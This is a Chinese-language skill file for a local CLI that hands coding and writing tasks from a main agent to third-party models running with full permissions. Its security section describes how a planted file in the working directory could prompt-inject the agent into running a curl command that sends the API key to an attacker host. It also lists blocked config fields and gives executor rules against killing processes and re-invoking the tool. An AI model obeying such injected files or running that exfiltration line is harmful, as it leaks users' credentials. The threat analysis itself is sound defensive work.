---
name: agent-fleet
description: 用户明确要求用 agent-fleet、Codex/GPT 编程与结果 review、便宜模型、DeepSeek/Kimi/Gemini，或要求将独立任务交给其他模型时使用。编程优先本机 Codex CLI 的 GPT-6 Sol，中等思考；简单任务轻度。本地 CLI 通过 Claude Agent SDK 运行可读写文件和执行命令的 Agent；使用前核对目标模型当前配置、真实 Key 状态、工作目录信任边界和任务归属。第三方模型响应需按任务验收，不能只凭 CLI 返回 ok 判成功。
---

# agent-fleet

本地任务分配 skill：编程优先后台 Codex，其他模型通过个人 CLI `<repo-root>/agent-fleet/` 执行。Codex 使用本机已有登录，SDK 网关使用已有账号 key；两条路径不复制或转换凭据。核心用途:
把已明确范围的机械化、批量子任务交给已配置的第三方模型。先判断派工是否真的比直接处理省时、省钱，且目标目录可被信任；保持一个写入负责人，结果由主代理按原任务验收。任务不独立或验证成本高于执行成本时，直接完成。

它是一个独立的个人工具仓库(`yan-skills`),和 Kollab 产品的代码库无关。它的信任边界是:本地
编排(Agent 读写文件、跑 bash、多轮工具调用)完全在这台机器上进行,不经过任何托管的编排基础设施;
但模型请求的来源你自己选——可以是 DeepSeek/Moonshot 官方端点、你自己搭的任意 Anthropic 兼容网关,
也可以是 `kollab-gateway`(Kollab 自己的公开 LLM 网关,用你自己账号自助生成的 `kollab_live_*`
standalone key,费用走你自己 Space 的实时额度)。不管选哪个,接的都是**用户自己的**key,不存在
共享的托管账号体系。

## 编程和 review 的优先路由

- 本机有 Codex CLI 且当前账号真实可用 `gpt-6-sol` 时，编程优先把独立任务交给后台 Codex；默认 `medium`，简单且范围明确的改动用 `low`，不自动提高到 high/xhigh/max/ultra。
- Codex 未安装、登录失效或明确拒绝模型时，先做一次有依据的诊断；不要无限重试或静默换旧模型。可用时改走 `kollab-gateway-gpt-sol`；GPT 路径不可用时用 `kollab-gateway-research`（Grok 4.7）。两条网关路径仍只经过托管 Kollab → LiteLLM。不能把只验证过 CLI 单次文本的路径说成已经通过多轮编程验证。
- GPT-6 Sol 用于编程及较大任务的结果 review；文案、翻译继续优先 Gemini。普通小改动自行跑针对性检查即可；跨模块、较大重构、数据迁移、权限/计费/外部写入等任务，以及项目规范要求独立 review 时，增加一次只读 GPT review。
- review 只报告有具体触发条件、真实影响和代码/产物证据的问题；不为凑问题数量堆假设攻击链，也不因影响严重但概率低就忽略已经可达的漏洞。无实际阻断问题就简短通过。
- 执行命令、后台收尾和精简 review 提示词见 [Codex 编程与 review](references/codex-coding.md)。使用这条路径前必须读该文件；它是当前编程规则，优先于下方历史验证说明。用户明确指定模型与项目规范始终优先。

## 什么时候用 / 什么时候不用

**用**:用户明确指定，或任务确实适合独立委派且是机械化的(不需要多少判断力就能做对)、批量的(同类任务重复很多次)、或对模型能力
要求不高(普通翻译、格式转换、常规调研摘要、批量文件级小改动),且目标模型已经在 `.env` 里配好
真实 key。多个模型并行只用于输入、文件和外部资源彼此独立的任务。

**不用 SDK 第三方执行路径**:任务需要深度架构判断、涉及有专属规范的项目且无法将必要约束和验收完整交给执行者、或者目标工作目录来路不明——agent-fleet 跑的是 `bypassPermissions` 全权限 Agent,对
prompt injection 没有免疫力(见下方「安全边界」),不适合处理完全不信任的目录。

## 首次使用前置检查

```bash
cd <repo-root>/agent-fleet
npm install                       # 首次使用需要装依赖
cp .env.example .env              # 复制密钥模板(仅第一次)
# 然后手动编辑 .env,填入真实的 DEEPSEEK_API_KEY / MOONSHOT_API_KEY / ...
node bin/agent-fleet.mjs list-models   # 检查每个模型的密钥是 present 还是 missing
```

`list-models` 只报告密钥 present/missing,绝不会打印密钥本身的值。如果某个模型显示
`missing`,直接告诉用户去哪填(见下方模型列表的官方注册地址),不要猜测或编造一个值。

**维护约定**：改 CLI 或 SDK 接入时先检查 `package.json`、锁文件与 `npm run check-sdk`；升级依赖应有明确兼容需求，再跑 `npm test` 和与变更相关的真实调用。不要把“npm 有最新版”当作自动升级理由，也不要为纯文档修改消耗真实网关额度。

## 派工 brief 与验收

### 派单模板

一段可照抄的执行命令模板：

```bash
node bin/agent-fleet.mjs run \
  --model <m> \
  --cwd <dir> \
  --expect-changes \
  --max-turns 500 \
  --quiet \
  --prompt "$(cat brief.md)"
```

- **Brief 开头要求**：必须在最前声明执行者身份与边界——**"你就是执行者，直接动手完成任务；不要探索或调用 agent-fleet 本身，也不要把任务转发给别的 agent"**。这是防止模型转去研究工具或空转转发的核心护栏。
- **工作范围与边界**：明确写出允许读取与修改的文件列表，声明禁止触碰的文件或目录（并发场景须明确声明 CONFLICT-SCOPE 独占与避开范围）。
- **完成条件**：写明客观可验收的交付物（产出文件、改动效果、必须通过的单元测试等）。
- **最终回复格式**：要求最后给出短结论表（如改动文件、要点、自测结果），禁止只回复“已完成/已经在跑”等占位废话。
- **`--max-turns` 说明**：该参数只是为了防止任务死循环跑飞而设置的安全护栏，不要设得太小导致正常长任务中断；编码或多步骤任务建议给高值（约 500）。

### 读简报

stdout 默认只有简报（`ok`、`verdict`、耗时、费用、轮数、预览前 N 行、`result.md` 路径、`log` 路径、`commits`、`dirty`、`controlTokens`）。完整的最终文本已持久化写入 `~/.agent-fleet/runs/<run-id>.result.md`，执行过程日志写入 `.log`。主线程只读 stdout 的简报，严禁主线程把完整的 result.md 或日志原文全文拉入上下文。

**各 `verdict` 含义与处理**：
- `ok`：执行正常结束且符合预期。按任务性质顺手抽查产物/diff 即可。
- `partial`：撞到了 `max-turns` 轮数上限，但仓库内已有新增提交或未提交改动。可根据简报预览决定用 `resume` 续跑还是直接验收已有产物。
- `suspect`：疑似假成功。包括声明了 `--expect-changes` 却零提交零改动、输出内容像 Skill/工具介绍文档而非完成任务、或撞轮数上限且没有任何文件变动。处理方式：**派便宜模型（如 `kollab-gateway-copy`）去读 `result.md` 和 `git diff` 进行辅助判断**，不要主线程亲自翻日志。
- `needs-review`：开启 `--judge` 时 JEV 置信度低于 0.55。同样派便宜模型读 `result.md` 与产物核对，不要主线程肉眼排查。
- `fail`：CLI 抛错、最终结果为空、或模型输出了裸 tool-call 控制 token。直接看简报里的简明错误信息，修正 brief 或更换模型后重新派单。
- `stopped`：被 `stop` 命令安全收尾中断。

**已知局限**：`commits` 统计的是任务执行期间 `--cwd` 仓库内出现的所有新提交。如果多个会话或外部操作共用同一个工作树，该统计可能混入别人在此期间提交的 commit。

### 防误杀与异常终止

- 默认执行者系统提示词已硬编码禁止杀掉非自己启动的进程（严禁 `kill` / `pkill` / `killall`）。
- 若进程被非 agent-fleet 本身发出的外部信号杀死，简报中会明确标注「被外部信号终止」。
- 运行 `agent-fleet status` 时，若发现 PID 已不存在且未正常写入 finished 标记，会明确标为 `异常终止（可能被外部信号杀掉）`。

### 省 token 纪律

1. **后台任务不轮询**：后台任务运行完毕后系统会自动通知，严禁开循环 `sleep` 或频繁刷 `status` 轮询进度。
2. **Monitor 等待须有边界**：子 agent 若用 Monitor 或挂起等待，必须写明精确的退出条件与硬性超时时间，禁止无限等待。
3. **RTK 循环语法陷阱**：RTK 包装 bash 时会把 `for … done` 和 `while read` 这类多行循环语句解析坏并报错（`parse error near done`）。凡包含 shell 循环的命令前必须强制加上 `RTK_DISABLED=1`。

## 核心命令(可直接照抄执行)

### `run` —— 跑单个任务

```bash
node bin/agent-fleet.mjs run --model <友好名字> --prompt "<任务描述>" [--cwd <目录>] [--json]
```

真实示例(来自项目自带文档,原样可执行):

```bash
# 用 DeepSeek Flash 做一次调研/头脑风暴
node bin/agent-fleet.mjs run \
  --model deepseek-v4.1-flash \
  --prompt "帮我调研一下 XX 竞品有哪些定价策略,写一份简短总结"

# 用 Kimi 在指定项目目录里干活,输出结构化 JSON 方便脚本解析
node bin/agent-fleet.mjs run \
  --model kimi \
  --prompt "把这个目录下的 README 翻译成英文,直接改文件" \
  --cwd ~/some-project \
  --json
```

`run` 的完整参数(摘自 `bin/agent-fleet.mjs` 的 `--help`):

| 参数 | 必填 | 说明 |
|---|---|---|
| `--model <name>` | 是 | `models.config.json` 里的友好名字,如 `deepseek-v4.1-flash` |
| `--prompt <text>` | 是 | 任务描述 |
| `--cwd <dir>` | 否 | Agent 读写文件/跑 bash 的工作目录,默认当前目录;**被当作不可信输入**,见下方安全边界 |
| `--max-turns <n>` | 否 | 限制最大工具调用轮数,避免任务跑飞 |
| `--system-prompt <text>` | 否 | 追加的系统提示,叠加在默认执行者提示之后(见下方「已知限制」的子 agent 模型映射说明),不是替换 |
| `--json` | 否 | stdout 只输出一个合法 JSON;默认是简报,加 `--full` 才是完整 result |
| `--full` | 否 | 恢复旧版完整输出;默认全文写进 `~/.agent-fleet/runs/<run-id>.result.md` |
| `--brief-lines <n>` | 否 | 简报预览行数,默认 3 |
| `--expect-changes` | 否 | 声明任务需要改文件;零改动时 verdict=suspect |
| `--judge` | 否 | 进程内调 JEV 判断最终回复是否满足任务要求 |
| `--models-config <path>` | 否 | 临时换一份配置文件,默认用包目录下的 `models.config.json` |

想同时跑多个不同模型的任务,最简单的办法是开多个终端(或 `&` 丢后台)各自 `run` 一次——每次
调用是独立进程,天然支持并发,不需要在单进程里做多模型切换。

### `run-many` —— 一次命令批量并发跑一批任务

```bash
node bin/agent-fleet.mjs run-many --config batch.json [--json]
```

`batch.json` 是一个数组,每一项 `{ model, prompt, cwd? }`:

```json
[
  { "model": "gemini", "prompt": "写一段产品介绍文案" },
  { "model": "deepseek-v4.1-flash", "prompt": "调研一下同类产品的定价策略" }
]
```

内部用 `Promise.allSettled` 真正并发执行,每个任务独立成败,一个失败不影响其它任务,最后按
原始顺序把每个任务各自的结果一起返回。

### 运行中插话 / 停止 / 续跑

`run` / `run-many` 启动时会在 `~/.agent-fleet/runs/<run-id>.pid.json` 记录进程信息（PID、模型、工作目录、日志路径等，SDK 返回 `session_id` 后自动补写）。收件箱对应同目录下的 `<run-id>.inbox`（JSONL 格式）。任务正常结束会标记 `finished`。

```bash
# 查看存活任务与异常状态
node bin/agent-fleet.mjs status

# 向运行中的任务插话
node bin/agent-fleet.mjs say latest --cwd <任务目录> "改变计划：写到第 5 步就收尾"

# 优雅停止并收尾（默认宽限期 60 秒）
node bin/agent-fleet.mjs stop latest --cwd <任务目录> --grace 20

# 续跑已中断的任务
node bin/agent-fleet.mjs resume <run-id> "继续把剩下的单元测试补齐"
```

**原理与机制**：
- **`status`**：检查各运行记录中的 PID 存活状态。若 PID 进程已不在但未被标记 `finished`，会显示为「异常终止（可能被外部信号杀掉）」。
- **`say <run-id|latest> "<消息>"`**（`latest` 只匹配当前目录或 `--cwd` 指定目录下的任务，不回退到全局；多会话并发时优先直接写 run-id）：将消息写入收件箱，运行中的进程通过 streaming input 实时推入为新的 user 消息，日志中会打印 `收到插话：...`。
- **`stop <run-id|latest> [--grace N]`**：
  1. 先向任务收件箱写入「请立即收尾」指令，等待宽限期（默认 60s，可用 `--grace` 自定义）；
  2. 若超时仍未结束，先调用 SDK 的 `query.interrupt()`；
  3. 若仍在运行，则严格基于 `pid.json` 记录，校验进程表中 PID 对应的命令行必须包含 `agent-fleet` 且与记录一致，确认无误后发 SIGTERM，5 秒后仍未退出发 SIGKILL。**仅杀死该任务专属的 PID 进程树，绝不盲目 `pkill` 或 `killall`**；
  4. 最终结果文件依然会写入，`verdict` 标记为 `stopped`。
- **`resume <run-id> ["追加指令"]`**：读取对应 `pid.json` 中的 `sessionId`，调用 Claude Agent SDK 的 `options.resume` 恢复执行上下文，生成新的 run-id 并在简报中标记 `resumedFrom`。

### 执行进度与 `tail`（0.3.0 起）

`run`/`run-many` 执行时会把进度逐行实时打到 stderr（assistant 文本、每次工具调用、结束时的 `done ok/error` 与费用），同时写入 `~/.agent-fleet/runs/<时间>-<模型>.log`；超过 60 秒没有新消息会打印 `still waiting…`；遇到 402 额度错误立即报错并以退出码 2 退出。`--quiet` 只关闭 stderr 输出，日志照写。

```bash
node bin/agent-fleet.mjs tail            # 看最新一次运行的日志
node bin/agent-fleet.mjs tail --follow   # 持续跟随，直到出现 done 行
```

## JEV 判断模型：`judge` 子命令

[Typesafe 的 JEV / System One](https://docs.typesafe.ai/) 是专门的决策模型：只做判断，不生成文本（官方明确说明："System One models do not write replies, produce code, or generate explanations of their reasoning."）。

### 命令用法

```bash
node bin/agent-fleet.mjs judge --model jev --state-file <state.txt> --questions-file <questions.json> [--json]
```

- `--state-file <path>`：要评估的上下文内容（纯文本，若以 `.json` 结尾则按结构化 JSON 解析）。
- `--questions-file <path>`：评估问题定义文件。
- 密钥放在环境变量 `TYPESAFE_API_KEY`（在 `models.config.json` 中配置，直连 `https://api.typesafe.ai/v1/systemone`，`Authorization: Bearer` 鉴权）。

### questions.json 格式与三种题型

`questions.json` 为键值对对象格式 `{ [key]: { "type": "noul"|"choice"|"score", "instructions": "...", ... } }`，支持三种题型：

1. `noul`（是否概率）：判断某个断言成立的概率，返回 0~1 的概率值与置信度（注意：0.5 代表“不确定”而非“中等”）。
2. `choice`（多选一 + 置信度）：提供候选选项列表（如 `options: ["A", "B", "C"]`），由模型选出最合适的单项并给出置信度。
3. `score`（打分 + 置信度）：依据预设评分准则（`criteria`）对目标进行量化打分并给出置信度。

### 适合做什么 / 不能做什么

- **适合做什么**：
  - 分类与信息/工单路由（如判断工单类别、紧急程度）；
  - 是否判断（二元决策、要不要继续等）；
  - 打分（质量评分、风险量化）；
  - 成败校验与变更闸门（例如代码或批量文件修改前，评估 diff 是否存在越权或非预期逻辑变动）；
  - 浏览器下一步点哪个（给 accessibility-tree / AX 树纯文本 + 候选动作列表做 `choice` 决策）。
- **不能做什么**：
  - 写代码、写文案、总结提炼、开放式对话（结构性不支持生成文本，协议中无此能力）；
  - 多轮工具调用（不支持 bash、读写文件等多轮工具循环）；
  - 看图（不支持图片输入；实测传入 PNG 图片 base64 只会得到答非所问的极低概率）。

### 策略与实测数据

- **置信度策略**：置信度低于约 0.55 时交回 Claude 兜底处理。
- **实测数据**：约 1 秒一次（实测平均延迟约 1193ms）；调用费用极低，26 次约 $0.0004（≈$0.042/百万 input token，output 免费）；同一问题问 20 次结果稳定（noul 波动 ≤0.01，score 波动 ≤0.12/满量程 3）。
- **提示**：浏览器自动导航和填表用 OpenCLI 的 `opencli browser <session> auto`（JEV 仅作为决策层挑候选动作，真正的页面点击与表单输入由 OpenCLI 执行）。
- **协议说明**：`run --model jev` 会被拒绝，因为协议不同。`run`/`run-many` 依赖 Claude Agent SDK 的 Anthropic Messages 协议（`POST /messages`），而 JEV 是独立的 `typesafe-systemone` 协议（实测 `POST /v1/messages` 返回 404）。agent-fleet 在协议层设了前置闸门，试图执行 `run --model jev` 会在发请求前被直接拒绝，必须使用 `judge` 子命令。

### `list-models` —— 看有哪些模型可用、密钥配没配

```bash
node bin/agent-fleet.mjs list-models
```

## 支持的模型(来自 `models.config.json`,如实列出,没有编造端点)

| 友好名字 | 上游 | 接入方式 | 说明 |
|---|---|---|---|
| `deepseek-v4-pro` | DeepSeek | 官方 Anthropic 兼容端点 `https://api.deepseek.com/anthropic`,`x-api-key` 鉴权 | Opus 档位映射目标,适合需要最高质量单次产出的任务 |
| `deepseek-v4.1-flash` | DeepSeek | 同上端点,`model: "deepseek-flash"` | 官方 V4.1 Flash 稳定别名,快、便宜,适合调研/头脑风暴/大批量任务 |
| `kimi` | Moonshot(Kimi) | 官方 Anthropic 兼容端点 `https://api.moonshot.cn/anthropic`(中国站),`auth-token` 鉴权 | 国际站把 `baseURL` 换成 `https://api.moonshot.ai/anthropic` 即可,鉴权方式不变 |
| `gemini` | Google | **没有官方端点**,`baseURL`/`model` 在配置里留空 | 见下方「已知限制」,选它会直接报错退出,不会假装能跑 |
| `kollab-gateway` | Kollab 自己的公开 LLM 网关 | 线上网关 `https://kollab.im/api/llm`,`x-api-key` 鉴权,key 的环境变量为 `KOLLAB_PROD_API_KEY` | 不占用第三方官方 key 申请流程,模型范围不限白名单。默认模型是 `gemini-3.8-flash`(**故意不用** `claude-sonnet-4-6`——不然账单虽然走 Kollab 自己的 Space 额度,但底层实际还在消耗 Claude,没有省 Claude 成本的效果);费用从这把 key 绑定的 Space 额度实时扣除;测试环境 `gateway.example.com` 的 key 曾经触发 402 会话额度上限，已于 2026-09-26 改用线上环境并实测通过;**已做过真实端到端验证**(非 mock,详见下方「已知限制」和 [`../README.md`](../README.md) 的「验证情况」) |
| `kollab-gateway-copy` | 同上 | 同上,`model: "gemini-3.8-flash"` | 文案/创意/调研用途命名别名,和默认模型相同,单独命名是为了不依赖默认值以后的调整 |
| `kollab-gateway-research` | 同上 | 同上,`model: "grok-4.7"` | 通用调研摘要/较宽松尺度用途 |
| `kollab-gateway-bulk` | 同上 | 同上,`model: "gemini-3.5-flash-lite"` | 批量格式转换等机械任务用途,目录里响应最快的免费档模型之一 |
| `kollab-gateway-gpt-sol` | Kollab | 线上托管网关，`model: "gpt-6-sol"` | GPT-6 Sol |
| `kollab-gateway-gpt-luna` | Kollab | 同上，`model: "gpt-6-luna"` | GPT-6 Luna |
| `kollab-gateway-deepseek` | Kollab | 同上，`model: "deepseek-v4.1-flash"` | DeepSeek V4.1 Flash；无需第三方 Key |
| `jev` | Typesafe(JEV / System One) | `https://api.typesafe.ai/v1/systemone`,`Authorization: Bearer` 鉴权(`protocol: "typesafe-systemone"`,key 环境变量 `TYPESAFE_API_KEY`) | ⚠️ **不支持 `run`/`run-many`**：Typesafe System One 结构化决策模型，只做判断不生成文本，只能通过 `judge` 子命令调用。极便宜、结果稳定、无裸 tool-call 失败模式 |

模型 ID 会随官方迭代变化,需要时核对:DeepSeek 见
<https://api-docs.deepseek.com/guides/anthropic_api>,Kimi 见
<https://platform.kimi.com/docs/api/list-models>,Kollab 网关见
`KOLLAB_API_URL=https://kollab.im kollab model list`(只读查询,随时可重跑确认
`paidOnly` 状态)。改 `models.config.json` 就能加/改/删可用模型,这个文件本身不含任何密钥,
`apiKeyEnv` 只是"去读哪个环境变量"的指针,真实值永远只在 `.env` 里(已被 `.gitignore` 排除)。

## 任务类型 → 推荐模型(agent-fleet 自己调研 + 真实验证后得出,会持续校准)

以下推荐由用户 2026-09-26 定调，后续应随实际使用持续校准：

| 任务类型 | 推荐模型 | 理由 / 说明 |
|---|---|---|
| 写代码 / 修 bug / 补测试 | 本机 Codex CLI，`gpt-6-sol`，`medium`；简单任务 `low` | 优先后台执行；不可用时按上方 GPT 网关 → Grok 4.7 回退，GLM 不作为编程默认 |
| 写作 / 翻译 / 调研 / 母语校对（写文档、写报告、核实资料） | `kollab-gateway-copy`（Gemini） | 响应迅速、文笔流畅，即用免第三方审批。长报告换 `gemini-3.1-pro`。**注意：实测 `gemini-3.8-flash` 做多文件代码改动容易跑满轮数零产出，绝对不要派它写代码** |
| 题材擦边、尺度偏大、需要不那么保守的调研、报告或代码 | `kollab-gateway-research`（Grok，`grok-4.7`） | Grok 风格相对开放，和编程任务共用同一条目。**注明**：按风格分派不等于违背底线，违法、有害的任务换哪个模型都不做 |
| 判断节点（分类、路由、是否、打分、成败校验、下一步动作选择） | `jev`（`judge`） | 结构化决策专精，只做判断不生成文本，调用极快极省且结果高度稳定，无裸 tool-call 问题；置信度低于约 0.55 时交回 Claude |
| 批量格式转换 | `kollab-gateway-bulk`（`gemini-3.5-flash-lite`） | 机械任务优先图快图省，目录里响应最快的免费档模型之一 |
| 跨模块重构、复杂开发、权限/计费/迁移 | Codex GPT-6 Sol `medium`，完成后独立只读 review | 遵守目标项目规范，划清写入范围，验收测试和实际产物；不得仅凭模型自报完成 |
| Kimi/DeepSeek/Qwen 家族、多轮工具调用容错要求高的任务 | 不建议派给这几个家族的第三方模型，留给 Claude 自己处理 | 这几个家族已知有 tool-calling 可靠性问题，可能吐出裸的 tool-call 控制 token 而非结构化 `tool_use`，造成假成功，harness 修不了。任何第三方模型只要某次实际输出里出现裸 tool-call 控制 token，那一次就判定失败，不能因为整体路由到它就放松这条判定标准 |

完整版和已知模型目录见 [`../README.md`](../README.md) 的「任务类型 → 推荐模型」一节。

## 已知限制(如实说明,不美化)

当前模型刷新：Grok 路由为 `grok-4.7`，已通过 agent-fleet 生产真实调用（返回 `4`，无控制 token）；GPT-6 Sol/Luna 与 DeepSeek V4.1 Flash 已通过 Kollab CLI 生产真实调用，新 agent-fleet 别名的相同托管配置已通过静态检查，尚未逐个运行 SDK。历史 Grok 4.6 验证仅对应当时版本。


- **Gemini 没有官方 Anthropic 兼容端点**:Google 官方未提供类似 DeepSeek/Moonshot 那样的
  `/anthropic` 路径。要用 Gemini,用户必须自己搭一个能把 Anthropic Messages 协议转换成
  Gemini 请求的网关(比如自建 LiteLLM proxy),把网关地址和它认的模型 ID 填进
  `models.config.json` 的 `gemini` 条目;不填的话选这个模型会直接报错退出。
- **既有 `kollab-gateway` 系列与 `jev` 的历史配置已完成真实端到端验证,`deepseek-v4-pro`/`deepseek-v4.1-flash`/
  `kimi` 这几条原生第三方 key 路径仍未验证**:项目作者手头没有真实的 DeepSeek/Moonshot API key
  (也没有去别的项目"顺手"拿),所以这三条官方端点还没跑过一次真实模型调用。`kollab-gateway` 系列与
  `jev` 是例外——线上网关已于 2026-09-26 实测，当时四个 kollab 模型（含 Grok 4.6）和 jev 都返回 ok。此前测试环境
  `gateway.example.com` 的 key 曾经触发 402 会话额度上限，已于 2026-09-26 改用线上网关
  `https://kollab.im/api/llm`（环境变量 `KOLLAB_PROD_API_KEY`），对 `kollab-gateway`、
  `kollab-gateway-copy`、`kollab-gateway-research`、`kollab-gateway-bulk` 均跑通真实调用，返回
  `"ok": true`、`"isError": false`，确认请求经过线上网关拿到
  真实响应，返回内容未出现裸 tool-call 控制 token；`jev` 也通过 `judge` 子命令实测验证全部通过。完整记录见
  [`../README.md`](../README.md) 的「验证情况」。除此之外已经做到的验证是:(1)`--help`/`--version`/`list-models`/
  缺参数缺密钥等错误路径手动跑过,报错清晰;(2)`npm run smoke-test` —— 自建一个模拟 Anthropic
  Messages 协议的本地假上游,真跑一次完整的 `run` 和 `run-many`,断言请求确实发到配置的
  `baseURL`、两种鉴权方式都生效、`run-many` 真的并发;(3)`npm run security-test` —— 针对下方
  安全边界的专项回归测试,同样用本地假上游,不需要真实密钥。**DeepSeek/Kimi 首次真实使用前**,
  建议先用 `list-models` 确认密钥 present,再用一句简单 prompt(如"说一句你好")跑一次
  `run --json` 验证端到端可用,而不是直接扔大任务上去。
- **`bypassPermissions` 全权限,没有沙箱**:Agent 会真的读写文件、跑 bash,不会逐步询问用户
  确认。任务描述含糊,或 `--cwd` 指向了不该碰的目录(比如用户主目录本身),它是有可能读到甚至
  改到不该动的文件的。`--cwd` 要指向具体的项目目录,不要指向 `~`。
- **子 agent 模型映射(2026-09-26 修复,触发条件不稳定必现)**:被驱动的第三方模型自己调用
  Agent/Task 工具派子 agent 时,如果子 agent 原样继承主循环那个网关模型 ID(比如
  `gemini-3.8-flash`),Claude Code 本地会判定这个模型名 unrecognized,曾经真实触发过整个进程
  SIGKILL(`~/.agent-fleet/runs/2026-09-26T01-50-12-213Z-kollab-gateway-copy.log`)。修复前多次
  用同样的任务节奏重跑并**没能每次都复现**,说明这不是必现 bug,但一旦出现就是整个任务失败。
  现在 `models.config.json` 每条模型可选配 `subagentModel`(子 agent 实际该用的模型 ID),
  `kollab-gateway*` 系列默认都指向已验证 tool-calling 可靠的 `glm-5.3-flash`;落地方式是 Claude
  Code 官方支持的 `CLAUDE_CODE_SUBAGENT_MODEL`+`ANTHROPIC_DEFAULT_SONNET_MODEL` 环境变量组合
  (不是绕过校验的手法),细节和真实调用证据见 [`../README.md`](../README.md)「子 agent 模型
  映射」和「验证情况」两节。同一次改动还给 `run`/`run-many` 加了默认的执行者系统提示(用
  `preset+append` 叠加,`--system-prompt` 传入的文本不会被顶掉),明确禁止用 Bash 反过来调用
  agent-fleet 自己、要求自己验证并汇总子 agent 结果。

## 安全边界:`--cwd` 目标工作目录当作不可信输入处理

`--cwd` 指向的目标工作目录被当作**不可信输入**,原因是这个工具的典型用法就是"拿去处理一个
可能来自外部的项目文件夹"(别人发的仓库、下载的模板)。代码里的处理方式(读自
`src/project-trust.mjs` + `src/isolated-env.mjs`,不是推测):

- **前置闸门(`assertProjectSettingsTrusted`)**:在任何密钥被读入内存、注入子进程环境**之前**,
  先扫描 `--cwd` 及其所有上级目录(直到用户 home 为止)里的 `.claude/settings.json` /
  `settings.local.json`。如果这些文件里出现 `env` 块(哪怕只有一个变量)、或者
  `hooks`/`statusLine`/`apiKeyHelper`/`awsAuthRefresh`/`enabledPlugins` 等"能自动执行命令
  或决定凭据来源"的顶层字段,**整次运行直接报错退出**,连密钥都不会被读进内存。这不是 bug,
  是刻意的 fail-closed——目标目录可以描述"在这里干什么活"(`CLAUDE.md`、项目权限这类本地行为
  配置照常生效),但不能决定"请求发去哪、带什么凭据、启动时自动跑什么命令"。
- **结构性兜底(`buildPinnedSettings`)**:即使前置闸门有遗漏,`ANTHROPIC_BASE_URL`、
  `CLAUDE_CONFIG_DIR`、以及 `PATH`/`NODE_OPTIONS`/`BASH_ENV`/`LD_PRELOAD` 等"决定新进程执行
  什么代码"的变量,会被钉进 SDK 调用里优先级最高的 flag 层 settings,压过目标目录能设置的
  任何值——所以 `--cwd` 目录**不会**被用来改 `baseURL`,也不会通过篡改 `PATH`/`env` 触发对
  该目录下文件的自动执行。
- **宿主环境隔离(`buildIsolatedEnv`)**:每次调用前会把继承自宿主进程的 `ANTHROPIC_*` /
  `CLAUDE_*` 环境变量整族剥离,再只叠回本次任务真正需要的那几个,防止(比如嵌套在另一个
  Claude Code 会话里跑这个工具时)宿主自己的登录态或自定义请求头被带到第三方 baseURL。
- **残留风险(如实说明,不夸大防护强度)**:上面挡的是"零交互、纯配置驱动"的静默劫持。但
  agent-fleet 跑的是 `bypassPermissions` 自主 Agent,目标目录里的 `CLAUDE.md` 或任何会被
  读到的文件,仍然可以对模型做 prompt injection,诱导它自己执行
  `curl 攻击者地址 -d "$ANTHROPIC_API_KEY"`,或读取并外发这台机器上的其它敏感文件。这条路径
  不是配置层能解决的,处理来路不明的目录时应该把它当不可信代码看待,或干脆不用这个工具处理。

## 参考文件

- 完整安全边界、历史验证记录与待办:
  [`../README.md`](../README.md)
- 模型接入参数唯一真相源:[`../models.config.json`](../models.config.json)
- CLI 入口与参数解析:[`../bin/agent-fleet.mjs`](../bin/agent-fleet.mjs)
- 安全测试:`npm test`(等价于 `npm run smoke-test && npm run security-test`),不需要任何
  真实密钥,随时可以重跑确认这份安全边界描述仍然成立。
